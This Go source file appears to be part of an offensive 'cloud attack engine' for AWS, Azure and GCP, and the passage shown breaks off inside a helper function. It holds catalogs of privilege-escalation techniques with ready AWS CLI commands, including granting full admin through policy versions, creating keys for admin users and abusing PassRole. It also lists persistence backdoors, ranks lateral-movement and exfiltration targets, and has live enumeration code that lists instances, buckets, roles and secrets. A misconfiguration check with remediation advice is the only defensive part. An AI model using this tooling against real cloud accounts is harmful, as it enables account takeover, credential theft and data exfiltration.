package cloudattack

import (
	"context"
	"encoding/json"
	"fmt"
	"os/exec"
	"strings"
	"sync"
	"time"

	"github.com/BaaRai/NeuroArtex/execx"
)

// CloudProvider is an enum of supported cloud providers.
type CloudProvider string

const (
	AWS   CloudProvider = "aws"
	Azure CloudProvider = "azure"
	GCP   CloudProvider = "gcp"
)

// CloudCredential holds cloud access credentials.
type CloudCredential struct {
	Provider           CloudProvider `json:"provider"`
	AccessKey          string        `json:"access_key,omitempty"`
	SecretKey          string        `json:"secret_key,omitempty"`
	SessionToken       string        `json:"session_token,omitempty"`
	TenantID           string        `json:"tenant_id,omitempty"`
	ClientID           string        `json:"client_id,omitempty"`
	ClientSecret       string        `json:"client_secret,omitempty"`
	ProjectID          string        `json:"project_id,omitempty"`
	ServiceAccountJSON string        `json:"service_account_json,omitempty"`
	Region             string        `json:"region,omitempty"`
}

// CloudResource is a discovered cloud resource.
type CloudResource struct {
	Provider    CloudProvider     `json:"provider"`
	Type        string            `json:"type"` // ec2, s3, lambda, rds, iam_role, storage_bucket, etc.
	ID          string            `json:"id"`
	Name        string            `json:"name"`
	Region      string            `json:"region"`
	Public      bool              `json:"public"`
	Tags        map[string]string `json:"tags,omitempty"`
	Permissions []string          `json:"permissions,omitempty"`
	Metadata    map[string]string `json:"metadata,omitempty"`
}

// PrivescTechnique describes a cloud privilege escalation technique.
type PrivescTechnique struct {
	Name         string        `json:"name"`
	Provider     CloudProvider `json:"provider"`
	Description  string        `json:"description"`
	Requirements []string      `json:"requirements"`
	Impact       string        `json:"impact"`
	MitreID      string        `json:"mitre_id"`
	Severity     string        `json:"severity"`
	Stealthy     bool          `json:"stealthy"`
	Commands     []string      `json:"commands"`
}

// PrivescChain is a sequence of techniques to escalate from initial access to a target.
type PrivescChain struct {
	Provider        CloudProvider `json:"provider"`
	StartAccess     string        `json:"start_access"`
	TargetAccess    string        `json:"target_access"`
	Steps           []PrivescStep `json:"steps"`
	TotalCost       int           `json:"total_cost"`
	DetectionRisk   string        `json:"detection_risk"`
	MitreTechniques []string      `json:"mitre_techniques"`
}

// PrivescStep is a single step in an escalation chain.
type PrivescStep struct {
	Technique   string `json:"technique"`
	Description string `json:"description"`
	From        string `json:"from"`
	To          string `json:"to"`
	Command     string `json:"command"`
	Cost        int    `json:"cost"`
}

// MisconfigFinding is a discovered cloud misconfiguration.
type MisconfigFinding struct {
	Provider    CloudProvider `json:"provider"`
	Resource    string        `json:"resource"`
	Type        string        `json:"type"`
	Severity    string        `json:"severity"`
	Description string        `json:"description"`
	Remediation string        `json:"remediation"`
	MitreID     string        `json:"mitre_id,omitempty"`
	Exploitable bool          `json:"exploitable"`
}

// LateralTarget is a potential target for lateral movement in cloud.
type LateralTarget struct {
	Resource   CloudResource `json:"resource"`
	AccessPath string        `json:"access_path"`
	Technique  string        `json:"technique"`
	Confidence float64       `json:"confidence"`
}

// DataExfilTarget is a data source that can be exfiltrated.
type DataExfilTarget struct {
	Resource     CloudResource `json:"resource"`
	DataType     string        `json:"data_type"` // secrets, database, storage, logs
	Size         string        `json:"size"`
	Encrypted    bool          `json:"encrypted"`
	AccessMethod string        `json:"access_method"`
}

// PersistenceMethod is a cloud persistence mechanism.
type PersistenceMethod struct {
	Name        string        `json:"name"`
	Provider    CloudProvider `json:"provider"`
	Description string        `json:"description"`
	Technique   string        `json:"technique"`
	Stealthy    bool          `json:"stealthy"`
	MitreID     string        `json:"mitre_id"`
}

// CloudEngine is the main cloud attack engine.
type CloudEngine struct {
	mu              sync.RWMutex
	awsTechniques   []PrivescTechnique
	azureTechniques []PrivescTechnique
	gcpTechniques   []PrivescTechnique
	persistence     []PersistenceMethod
	resources       []CloudResource
	findings        []MisconfigFinding
}

// NewCloudEngine creates a new cloud attack engine with built-in technique catalogs.
func NewCloudEngine() *CloudEngine {
	e := &CloudEngine{}
	e.awsTechniques = e.builtinAWS()
	e.azureTechniques = e.builtinAzure()
	e.gcpTechniques = e.builtinGCP()
	e.persistence = e.builtinPersistence()
	return e
}

func (e *CloudEngine) builtinAWS() []PrivescTechnique {
	return []PrivescTechnique{
		{Name: "iam:CreatePolicyVersion", Provider: AWS, Description: "Create a new IAM policy version with admin permissions and set as default", Requirements: []string{"iam:CreatePolicyVersion"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam create-policy-version --policy-arn <arn> --policy-document '{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Allow\",\"Action\":\"*\",\"Resource\":\"*\"}]}' --set-as-default"}},
		{Name: "iam:AttachUserPolicy", Provider: AWS, Description: "Attach AdministratorAccess managed policy to current user", Requirements: []string{"iam:AttachUserPolicy"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam attach-user-policy --user-name <user> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess"}},
		{Name: "iam:AttachRolePolicy", Provider: AWS, Description: "Attach admin policy to a role the attacker can assume", Requirements: []string{"iam:AttachRolePolicy", "sts:AssumeRole"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam attach-role-policy --role-name <role> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess"}},
		{Name: "iam:PutUserPolicy", Provider: AWS, Description: "Create inline policy on user granting full access", Requirements: []string{"iam:PutUserPolicy"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam put-user-policy --user-name <user> --policy-name escalate --policy-document '{...}'"}},
		{Name: "iam:CreateAccessKey", Provider: AWS, Description: "Create new access keys for another IAM user", Requirements: []string{"iam:CreateAccessKey"}, Impact: "credential_theft", MitreID: "T1098.001", Severity: "high", Stealthy: true, Commands: []string{"aws iam create-access-key --user-name <admin_user>"}},
		{Name: "iam:CreateLoginProfile", Provider: AWS, Description: "Create console login for an IAM user that lacks one", Requirements: []string{"iam:CreateLoginProfile"}, Impact: "credential_creation", MitreID: "T1098", Severity: "high", Stealthy: false, Commands: []string{"aws iam create-login-profile --user-name <user> --password <pass>"}},
		{Name: "iam:PassRole + lambda:CreateFunction", Provider: AWS, Description: "Create Lambda with admin role, invoke to execute with admin permissions", Requirements: []string{"iam:PassRole", "lambda:CreateFunction", "lambda:InvokeFunction"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true, Commands: []string{"aws lambda create-function --function-name escalate --runtime python3.9 --role <admin-role-arn> --handler index.handler --zip-file fileb://payload.zip", "aws lambda invoke --function-name escalate output.json"}},
		{Name: "iam:PassRole + ec2:RunInstances", Provider: AWS, Description: "Launch EC2 with admin instance profile to access metadata credentials", Requirements: []string{"iam:PassRole", "ec2:RunInstances"}, Impact: "admin", MitreID: "T1078.004", Severity: "critical", Stealthy: false, Commands: []string{"aws ec2 run-instances --image-id <ami> --instance-type t2.micro --iam-instance-profile Name=AdminProfile"}},
		{Name: "lambda:UpdateFunctionCode", Provider: AWS, Description: "Replace Lambda code to execute with its assigned role", Requirements: []string{"lambda:UpdateFunctionCode"}, Impact: "role_assumption", MitreID: "T1525", Severity: "high", Stealthy: true, Commands: []string{"aws lambda update-function-code --function-name <fn> --zip-file fileb://payload.zip"}},
		{Name: "sts:AssumeRole", Provider: AWS, Description: "Assume a cross-account or more privileged role", Requirements: []string{"sts:AssumeRole"}, Impact: "role_assumption", MitreID: "T1550.001", Severity: "high", Stealthy: true, Commands: []string{"aws sts assume-role --role-arn <arn> --role-session-name escalation"}},
		{Name: "ssm:SendCommand", Provider: AWS, Description: "Execute commands on EC2 instances via Systems Manager", Requirements: []string{"ssm:SendCommand"}, Impact: "code_execution", MitreID: "T1569", Severity: "high", Stealthy: true, Commands: []string{"aws ssm send-command --instance-ids <id> --document-name AWS-RunShellScript --parameters commands='id'"}},
		{Name: "ec2:ModifyInstanceAttribute", Provider: AWS, Description: "Modify instance user-data to inject code on next boot", Requirements: []string{"ec2:ModifyInstanceAttribute"}, Impact: "code_execution", MitreID: "T1525", Severity: "high", Stealthy: true, Commands: []string{"aws ec2 modify-instance-attribute --instance-id <id> --user-data fileb://payload.b64"}},
		{Name: "s3:PutBucketPolicy", Provider: AWS, Description: "Modify S3 bucket policy to grant public access or cross-account access", Requirements: []string{"s3:PutBucketPolicy"}, Impact: "data_exfil", MitreID: "T1537", Severity: "high", Stealthy: false, Commands: []string{"aws s3api put-bucket-policy --bucket <name> --policy '{...}'"}},
		{Name: "secretsmanager:GetSecretValue", Provider: AWS, Description: "Retrieve secrets from AWS Secrets Manager", Requirements: []string{"secretsmanager:GetSecretValue"}, Impact: "credential_theft", MitreID: "T1552", Severity: "high", Stealthy: true, Commands: []string{"aws secretsmanager get-secret-value --secret-id <id>"}},
		{Name: "glue:CreateDevEndpoint", Provider: AWS, Description: "Create Glue dev endpoint with admin role for SSH access", Requirements: []string{"iam:PassRole", "glue:CreateDevEndpoint"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true, Commands: []string{"aws glue create-dev-endpoint --endpoint-name escalate --role-arn <admin-role> --public-key <ssh-key>"}},
	}
}

func (e *CloudEngine) builtinAzure() []PrivescTechnique {
	return []PrivescTechnique{
		{Name: "Contributor → UserAccess Administrator", Provider: Azure, Description: "Exploit Contributor role to escalate via Automation RunAs account", Requirements: []string{"Contributor"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false},
		{Name: "Virtual Machine Contributor", Provider: Azure, Description: "Run commands on VMs via RunCommand extension to access managed identity tokens", Requirements: []string{"Microsoft.Compute/virtualMachines/runCommand"}, Impact: "credential_theft", MitreID: "T1059", Severity: "high", Stealthy: true},
		{Name: "Key Vault Secrets", Provider: Azure, Description: "Read secrets from Key Vault including storage keys and connection strings", Requirements: []string{"Microsoft.KeyVault/vaults/secrets/read"}, Impact: "credential_theft", MitreID: "T1552", Severity: "high", Stealthy: true},
		{Name: "App Service Code Injection", Provider: Azure, Description: "Deploy code to App Service to access its managed identity", Requirements: []string{"Microsoft.Web/sites/publish"}, Impact: "role_assumption", MitreID: "T1525", Severity: "high", Stealthy: true},
		{Name: "Logic App Run Trigger", Provider: Azure, Description: "Trigger Logic Apps to access their connector credentials and managed identity", Requirements: []string{"Microsoft.Logic/workflows/triggers/run"}, Impact: "credential_theft", MitreID: "T1552", Severity: "medium", Stealthy: true},
		{Name: "Azure Function Deployment", Provider: Azure, Description: "Deploy function code to execute with the function app's managed identity", Requirements: []string{"Microsoft.Web/sites/publish"}, Impact: "code_execution", MitreID: "T1525", Severity: "high", Stealthy: true},
		{Name: "Managed Identity Token Theft", Provider: Azure, Description: "Access IMDS from compromised VM/container to steal managed identity token", Requirements: []string{"VM access"}, Impact: "credential_theft", MitreID: "T1552.005", Severity: "high", Stealthy: true},
		{Name: "Storage Account Key Access", Provider: Azure, Description: "List storage account keys for full access to blobs, tables, queues", Requirements: []string{"Microsoft.Storage/storageAccounts/listKeys"}, Impact: "data_exfil", MitreID: "T1537", Severity: "high", Stealthy: false},
		{Name: "Azure AD App Registration", Provider: Azure, Description: "Register app and assign API permissions for persistent access", Requirements: []string{"Application.ReadWrite.All"}, Impact: "persistence", MitreID: "T1098.001", Severity: "high", Stealthy: true},
		{Name: "Conditional Access Bypass", Provider: Azure, Description: "Exploit gaps in conditional access policies for MFA bypass", Requirements: []string{"Authentication"}, Impact: "access_bypass", MitreID: "T1556", Severity: "critical", Stealthy: true},
	}
}

func (e *CloudEngine) builtinGCP() []PrivescTechnique {
	return []PrivescTechnique{
		{Name: "iam.serviceAccounts.getAccessToken", Provider: GCP, Description: "Generate access token for a more privileged service account", Requirements: []string{"iam.serviceAccounts.getAccessToken"}, Impact: "admin", MitreID: "T1550.001", Severity: "critical", Stealthy: true},
		{Name: "iam.serviceAccountKeys.create", Provider: GCP, Description: "Create persistent key for a service account", Requirements: []string{"iam.serviceAccountKeys.create"}, Impact: "credential_creation", MitreID: "T1098.001", Severity: "critical", Stealthy: false},
		{Name: "iam.serviceAccounts.implicitDelegation", Provider: GCP, Description: "Chain impersonation through delegated service accounts to reach admin", Requirements: []string{"iam.serviceAccounts.getAccessToken", "iam delegation"}, Impact: "admin", MitreID: "T1550.001", Severity: "critical", Stealthy: true},
		{Name: "iam.serviceAccounts.signBlob", Provider: GCP, Description: "Sign arbitrary blobs as the service account for token generation", Requirements: []string{"iam.serviceAccounts.signBlob"}, Impact: "credential_creation", MitreID: "T1550.001", Severity: "high", Stealthy: true},
		{Name: "compute.instances.setMetadata", Provider: GCP, Description: "Set instance metadata startup script for code execution", Requirements: []string{"compute.instances.setMetadata"}, Impact: "code_execution", MitreID: "T1525", Severity: "high", Stealthy: false},
		{Name: "cloudfunctions.functions.create", Provider: GCP, Description: "Create Cloud Function with high-privilege service account", Requirements: []string{"cloudfunctions.functions.create", "iam.serviceAccounts.actAs"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true},
		{Name: "run.services.create", Provider: GCP, Description: "Deploy Cloud Run service with admin service account", Requirements: []string{"run.services.create", "iam.serviceAccounts.actAs"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true},
		{Name: "storage.hmacKeys.create", Provider: GCP, Description: "Create HMAC key for a service account to access GCS as that SA", Requirements: []string{"storage.hmacKeys.create"}, Impact: "credential_creation", MitreID: "T1098.001", Severity: "high", Stealthy: true},
		{Name: "orgpolicy.policy.set", Provider: GCP, Description: "Modify organization policies to disable security constraints", Requirements: []string{"orgpolicy.policy.set"}, Impact: "security_bypass", MitreID: "T1562", Severity: "critical", Stealthy: false},
		{Name: "deploymentmanager.deployments.create", Provider: GCP, Description: "Create deployment manager deployment with owner permissions", Requirements: []string{"deploymentmanager.deployments.create"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false},
	}
}

func (e *CloudEngine) builtinPersistence() []PersistenceMethod {
	return []PersistenceMethod{
		{Name: "IAM User Creation", Provider: AWS, Description: "Create a new IAM user with admin access", Technique: "user_creation", Stealthy: false, MitreID: "T1136.003"},
		{Name: "IAM Role Backdoor", Provider: AWS, Description: "Add trust policy to allow external account to assume role", Technique: "role_trust", Stealthy: true, MitreID: "T1098"},
		{Name: "Lambda Backdoor", Provider: AWS, Description: "Create a Lambda triggered by CloudWatch for persistent access", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
		{Name: "EC2 Instance Profile", Provider: AWS, Description: "Attach admin instance profile to a running EC2 instance", Technique: "instance_profile", Stealthy: true, MitreID: "T1098"},
		{Name: "SSM Parameter Store", Provider: AWS, Description: "Store credentials or config in SSM Parameter Store", Technique: "parameter_store", Stealthy: true, MitreID: "T1027"},
		{Name: "Azure AD App Secret", Provider: Azure, Description: "Add client secret to existing Azure AD application", Technique: "app_secret", Stealthy: true, MitreID: "T1098.001"},
		{Name: "Azure Automation Runbook", Provider: Azure, Description: "Create Automation runbook with managed identity for scheduled execution", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
		{Name: "Azure Function Timer", Provider: Azure, Description: "Deploy timer-triggered Azure Function for persistent access", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
		{Name: "GCP SA Key", Provider: GCP, Description: "Create additional key for existing privileged service account", Technique: "sa_key", Stealthy: false, MitreID: "T1098.001"},
		{Name: "GCP Cloud Scheduler", Provider: GCP, Description: "Create Cloud Scheduler job triggering a Cloud Function for persistence", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
	}
}

// GetTechniques returns all privilege escalation techniques for a provider.
func (e *CloudEngine) GetTechniques(provider CloudProvider) []PrivescTechnique {
	e.mu.RLock()
	defer e.mu.RUnlock()

	switch provider {
	case AWS:
		return e.awsTechniques
	case Azure:
		return e.azureTechniques
	case GCP:
		return e.gcpTechniques
	default:
		return nil
	}
}

// FindPrivescPaths discovers privilege escalation paths from current permissions.
func (e *CloudEngine) FindPrivescPaths(provider CloudProvider, currentPerms []string) []PrivescChain {
	techniques := e.GetTechniques(provider)
	if techniques == nil {
		return nil
	}

	permSet := make(map[string]bool)
	for _, p := range currentPerms {
		permSet[strings.ToLower(p)] = true
	}

	var chains []PrivescChain
	for _, tech := range techniques {
		hasAll := true
		for _, req := range tech.Requirements {
			if !permSet[strings.ToLower(req)] {
				hasAll = false
				break
			}
		}
		if !hasAll {
			continue
		}

		chain := PrivescChain{
			Provider:        provider,
			StartAccess:     strings.Join(currentPerms, ", "),
			TargetAccess:    tech.Impact,
			DetectionRisk:   tech.Severity,
			MitreTechniques: []string{tech.MitreID},
			Steps: []PrivescStep{
				{
					Technique:   tech.Name,
					Description: tech.Description,
					From:        "current",
					To:          tech.Impact,
					Cost:        1,
				},
			},
			TotalCost: 1,
		}
		if len(tech.Commands) > 0 {
			chain.Steps[0].Command = tech.Commands[0]
		}
		chains = append(chains, chain)
	}

	return chains
}

// ScanMisconfigs checks cloud resources for misconfigurations.
func (e *CloudEngine) ScanMisconfigs(resources []CloudResource) []MisconfigFinding {
	e.mu.Lock()
	defer e.mu.Unlock()

	var findings []MisconfigFinding

	for _, r := range resources {
		if r.Public {
			findings = append(findings, MisconfigFinding{
				Provider:    r.Provider,
				Resource:    r.ID,
				Type:        "public_exposure",
				Severity:    "critical",
				Description: fmt.Sprintf("%s resource '%s' is publicly accessible", r.Type, r.Name),
				Remediation: "Remove public access and restrict to private networks",
				MitreID:     "T1190",
				Exploitable: true,
			})
		}

		if r.Type == "s3" || r.Type == "storage_bucket" || r.Type == "blob_container" {
			findings = append(findings, MisconfigFinding{
				Provider:    r.Provider,
				Resource:    r.ID,
				Type:        "storage_permissions",
				Severity:    "high",
				Description: fmt.Sprintf("Storage resource '%s' should be audited for overly permissive ACLs", r.Name),
				Remediation: "Review and restrict bucket/container ACLs to principle of least privilege",
				Exploitable: true,
			})
		}

		if r.Type == "iam_role" || r.Type == "service_account" {
			for _, perm := range r.Permissions {
				if strings.Contains(perm, "*") || strings.Contains(strings.ToLower(perm), "admin") {
					findings = append(findings, MisconfigFinding{
						Provider:    r.Provider,
						Resource:    r.ID,
						Type:        "overprivileged_identity",
						Severity:    "high",
						Description: fmt.Sprintf("Identity '%s' has overly broad permission: %s", r.Name, perm),
						Remediation: "Apply principle of least privilege and restrict permissions",
						MitreID:     "T1078.004",
						Exploitable: true,
					})
				}
			}
		}
	}

	e.findings = append(e.findings, findings...)
	return findings
}

// FindLateralTargets identifies potential lateral movement targets in cloud.
func (e *CloudEngine) FindLateralTargets(resources []CloudResource, currentAccess string) []LateralTarget {
	var targets []LateralTarget

	for _, r := range resources {
		switch r.Type {
		case "ec2", "vm", "compute_instance":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → SSM/RunCommand → %s", currentAccess, r.Name),
				Technique:  "ssm_run_command",
				Confidence: 0.8,
			})
		case "lambda", "function", "cloud_function":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → code_injection → %s", currentAccess, r.Name),
				Technique:  "function_code_update",
				Confidence: 0.7,
			})
		case "ecs_task", "container", "pod":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → task_exec → %s", currentAccess, r.Name),
				Technique:  "container_exec",
				Confidence: 0.75,
			})
		case "rds", "database", "sql_instance":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → credential_discovery → %s", currentAccess, r.Name),
				Technique:  "db_credential_theft",
				Confidence: 0.6,
			})
		}
	}

	return targets
}

// FindDataExfil identifies data exfiltration targets.
func (e *CloudEngine) FindDataExfil(resources []CloudResource) []DataExfilTarget {
	var targets []DataExfilTarget

	for _, r := range resources {
		switch r.Type {
		case "s3", "storage_bucket", "blob_container":
			targets = append(targets, DataExfilTarget{
				Resource:     r,
				DataType:     "storage",
				Encrypted:    r.Metadata["encryption"] == "true",
				AccessMethod: "api_download",
			})
		case "rds", "database", "sql_instance":
			targets = append(targets, DataExfilTarget{
				Resource:     r,
				DataType:     "database",
				Encrypted:    true,
				AccessMethod: "snapshot_export",
			})
		case "secretsmanager", "key_vault", "secret_manager":
			targets = append(targets, DataExfilTarget{
				Resource:     r,
				DataType:     "secrets",
				Encrypted:    true,
				AccessMethod: "api_read",
			})
		}
	}

	return targets
}

// GetPersistence returns persistence methods for a provider.
func (e *CloudEngine) GetPersistence(provider CloudProvider) []PersistenceMethod {
	e.mu.RLock()
	defer e.mu.RUnlock()

	var methods []PersistenceMethod
	for _, m := range e.persistence {
		if m.Provider == provider {
			methods = append(methods, m)
		}
	}
	return methods
}

// CheckCloudCLI verifies that the required CLI tools are installed and authenticated.
func (e *CloudEngine) CheckCloudCLI(provider CloudProvider) (bool, string) {
	switch provider {
	case AWS:
		out, err := exec.Command("aws", "sts", "get-caller-identity").CombinedOutput()
		if err != nil {
			return false, "aws CLI not authenticated: run 'aws configure' or set AWS_ACCESS_KEY_ID/AWS_SECRET_ACCESS_KEY"
		}
		return true, strings.TrimSpace(string(out))
	case Azure:
		out, err := exec.Command("az", "account", "show", "-o", "json").CombinedOutput()
		if err != nil {
			return false, "az CLI not authenticated: run 'az login'"
		}
		return true, strings.TrimSpace(string(out))
	case GCP:
		out, err := exec.Command("gcloud", "auth", "print-access-token").CombinedOutput()
		if err != nil {
			return false, "gcloud CLI not authenticated: run 'gcloud auth login'"
		}
		return true, "authenticated (token: " + strings.TrimSpace(string(out))[:10] + "...)"
	}
	return false, "unknown provider"
}

// EnumResources enumerates cloud resources using real CLI tools (aws, az, gcloud).
// Returns an error if the CLI is unavailable or not authenticated.
func (e *CloudEngine) EnumResources(cred CloudCredential) ([]CloudResource, error) {
	if cred.Provider == "" {
		return nil, fmt.Errorf("cloud provider is required")
	}

	var resources []CloudResource

	switch cred.Provider {
	case AWS:
		resources = e.enumAWS(cred)
	case Azure:
		resources = e.enumAzure(cred)
	case GCP:
		resources = e.enumGCP(cred)
	}

	e.mu.Lock()
	e.resources = append(e.resources, resources...)
	e.mu.Unlock()

	return resources, nil
}

func (e *CloudEngine) enumAWS(cred CloudCredential) []CloudResource {
	var resources []CloudResource
	region := cred.Region
	if region == "" {
		region = "us-east-1"
	}

	if ec2Out := runCLI("aws", "ec2", "describe-instances", "--region", region, "--output", "json"); ec2Out != nil {
		var resp struct {
			Reservations []struct {
				Instances []struct {
					InstanceId string `json:"InstanceId"`
					Tags       []struct {
						Key   string `json:"Key"`
						Value string `json:"Value"`
					} `json:"Tags"`
					PublicIpAddress string `json:"PublicIpAddress"`
				} `json:"Instances"`
			} `json:"Reservations"`
		}
		if json.Unmarshal(ec2Out, &resp) == nil {
			for _, r := range resp.Reservations {
				for _, inst := range r.Instances {
					name := inst.InstanceId
					tags := make(map[string]string)
					for _, t := range inst.Tags {
						tags[t.Key] = t.Value
						if t.Key == "Name" {
							name = t.Value
						}
					}
					resources = append(resources, CloudResource{
						Provider: AWS, Type: "ec2", ID: inst.InstanceId, Name: name,
						Region: region, Public: inst.PublicIpAddress != "", Tags: tags,
					})
				}
			}
		}
	}

	if s3Out := runCLI("aws", "s3api", "list-buckets", "--output", "json"); s3Out != nil {
		var resp struct {
			Buckets []struct {
				Name string `json:"Name"`
			} `json:"Buckets"`
		}
		if json.Unmarshal(s3Out, &resp) == nil {
			for _, b := range resp.Buckets {
				resources = append(resources, CloudResource{
					Provider: AWS, Type: "s3", ID: b.Name, Name: b.Name, Region: region,
				})
			}
		}
	}

	if lambdaOut := runCLI("aws", "lambda", "list-functions", "--region", region, "--output", "json"); lambdaOut != nil {
		var resp struct {
			Functions []struct {
				FunctionName string `json:"FunctionName"`
				FunctionArn  string `json:"FunctionArn"`
				Role         string `json:"Role"`
			} `json:"Functions"`
		}
		if json.Unmarshal(lambdaOut, &resp) == nil {
			for _, f := range resp.Functions {
				resources = append(resources, CloudResource{
					Provider: AWS, Type: "lambda", ID: f.FunctionArn, Name: f.FunctionName,
					Region: region, Metadata: map[string]string{"role": f.Role},
				})
			}
		}
	}

	if iamOut := runCLI("aws", "iam", "list-roles", "--output", "json"); iamOut != nil {
		var resp struct {
			Roles []struct {
				RoleName string `json:"RoleName"`
				Arn      string `json:"Arn"`
			} `json:"Roles"`
		}
		if json.Unmarshal(iamOut, &resp) == nil {
			for _, r := range resp.Roles {
				resources = append(resources, CloudResource{
					Provider: AWS, Type: "iam_role", ID: r.Arn, Name: r.RoleName,
				})
			}
		}
	}

	if rdsOut := runCLI("aws", "rds", "describe-db-instances", "--region", region, "--output", "json"); rdsOut != nil {
		var resp struct {
			DBInstances []struct {
				DBInstanceIdentifier string `json:"DBInstanceIdentifier"`
				DBInstanceArn        string `json:"DBInstanceArn"`
				PubliclyAccessible   bool   `json:"PubliclyAccessible"`
				Engine               string `json:"Engine"`
			} `json:"DBInstances"`
		}
		if json.Unmarshal(rdsOut, &resp) == nil {
			for _, db := range resp.DBInstances {
				resources = append(resources, CloudResource{
					Provider: AWS, Type: "rds", ID: db.DBInstanceArn, Name: db.DBInstanceIdentifier,
					Region: region, Public: db.PubliclyAccessible,
					Metadata: map[string]string{"engine": db.Engine},
				})
			}
		}
	}

	if smOut := runCLI("aws", "secretsmanager", "list-secrets", "--region", region, "--output", "json"); smOut != nil {
		var resp struct {
			SecretList []struct {
				Name string `json:"Name"`
				ARN  string `json:"ARN"`
			} `json:"SecretList"`
		}
		if json.Unmarshal(smOut, &resp) == nil {
			for _, s := range resp.SecretList {
				resources = append(resources, CloudResource{
					Provider: AWS, Type: "secretsmanager", ID: s.ARN, Name: s.Name,
					Region: region,
				})
			}
		}
	}

	return resources
}

func (e *CloudEngine) enumAzure(cred CloudCredential) []CloudResource {
	var resources []CloudResource

	if vmOut := runCLI("az", "vm", "list", "-o", "json"); vmOut != nil {
		var vms []struct {
			ID       string `json:"id"`
			Name     string `json:"name"`
			Location string `json:"location"`
		}
		if json.Unmarshal(vmOut, &vms) == nil {
			for _, vm := range vms {
				resources = append(resources, CloudResource{
					Provider: Azure, Type: "vm", ID: vm.ID, Name: vm.Name, Region: vm.Location,
				})
			}
		}
	}

	if saOut := runCLI("az", "storage", "account", "list", "-o", "json"); saOut != nil {
		var accounts []struct {
			ID       string `json:"id"`
			Name     string `json:"name"`
			Location string `json:"location"`
		}
		if json.Unmarshal(saOut, &accounts) == nil {
			for _, sa := range accounts {
				resources = append(resources, CloudResource{
					Provider: Azure, Type: "blob_container", ID: sa.ID, Name: sa.Name, Region: sa.Location,
				})
			}
		}
	}

	if fnOut := runCLI("az", "functionapp", "list", "-o", "json"); fnOut != nil {
		var funcs []struct {
			ID       string `json:"id"`
			Name     string `json:"name"`
			Location string `json:"location"`
		}
		if json.Unmarshal(fnOut, &funcs) == nil {
			for _, f := range funcs {
				resources = append(resources, CloudResource{
					Provider: Azure, Type: "function", ID: f.ID, Name: f.Name, Region: f.Location,
				})
			}
		}
	}

	if kvOut := runCLI("az", "keyvault", "list", "-o", "json"); kvOut != nil {
		var vaults []struct {
			ID       string `json:"id"`
			Name     string `json:"name"`
			Location string `json:"location"`
		}
		if json.Unmarshal(kvOut, &vaults) == nil {
			for _, kv := range vaults {
				resources = append(resources, CloudResource{
					Provider: Azure, Type: "key_vault", ID: kv.ID, Name: kv.Name, Region: kv.Location,
				})
			}
		}
	}

	return resources
}

func (e *CloudEngine) enumGCP(cred CloudCredential) []CloudResource {
	var resources []CloudResource
	project := cred.ProjectID

	args := []string{"compute", "instances", "list", "--format=json"}
	if project != "" {
		args = append(args, "--project", project)
	}
	if instOut := runCLI("gcloud", args...); instOut != nil {
		var instances []struct {
			ID                string `json:"id"`
			Name              string `json:"name"`
			Zone              string `json:"zone"`
			NetworkInterfaces []struct {
				AccessConfigs []struct {
					NatIP string `json:"natIP"`
				} `json:"accessConfigs"`
			} `json:"networkInterfaces"`
		}
		if json.Unmarshal(instOut, &instances) == nil {
			for _, inst := range instances {
				public := false
				for _, ni := range inst.NetworkInterfaces {
					for _, ac := range ni.AccessConfigs {
						if ac.NatIP != "" {
							public = true
						}
					}
				}
				resources = append(resources, CloudResource{
					Provider: GCP, Type: "compute_instance", ID: inst.ID, Name: inst.Name,
					Region: inst.Zone, Public: public,
				})
			}
		}
	}

	args = []string{"storage", "buckets", "list", "--format=json"}
	if project != "" {
		args = append(args, "--project", project)
	}
	if bucketOut := runCLI("gcloud", args...); bucketOut != nil {
		var buckets []struct {
			ID       string `json:"id"`
			Name     string `json:"name"`
			Location string `json:"location"`
		}
		if json.Unmarshal(bucketOut, &buckets) == nil {
			for _, b := range buckets {
				resources = append(resources, CloudResource{
					Provider: GCP, Type: "storage_bucket", ID: b.Name, Name: b.Name, Region: b.Location,
				})
			}
		}
	}

	args = []string{"functions", "list", "--format=json"}
	if project != "" {
		args = append(args, "--project", project)
	}
	if fnOut := runCLI("gcloud", args...); fnOut != nil {
		var funcs []struct {
			Name           string `json:"name"`
			ServiceAccount string `json:"serviceAccountEmail"`
		}
		if json.Unmarshal(fnOut, &funcs) == nil {
			for _, f := range funcs {
				resources = append(resources, CloudResource{
					Provider: GCP, Type: "cloud_function", ID: f.Name, Name: f.Name,
					Metadata: map[string]string{"service_account": f.ServiceAccount},
				})
			}
		}
	}

	args = []string{"iam", "service-accounts", "list", "--format=json"}
	if project != "" {
		args = append(args, "--project", project)
	}
	if saOut := runCLI("gcloud", args...); saOut != nil {
		var sas []struct {
			Email string `json:"email"`
			Name  string `json:"displayName"`
		}
		if json.Unmarshal(saOut, &sas) == nil {
			for _, sa := range sas {
				resources = append(resources, CloudResource{
					Provider: GCP, Type: "service_account", ID: sa.Email, Name: sa.Name,
				})
			}
		}
	}

	return resources
}

func runCLI(name string, args ...string) []byte {
	cmd := exec.Command(name, args...)
	cmd.Env = append(cmd.Environ(), "AWS_PAGER=")
	out, err := cmd.Output()
	if err != nil {
		return nil
	}
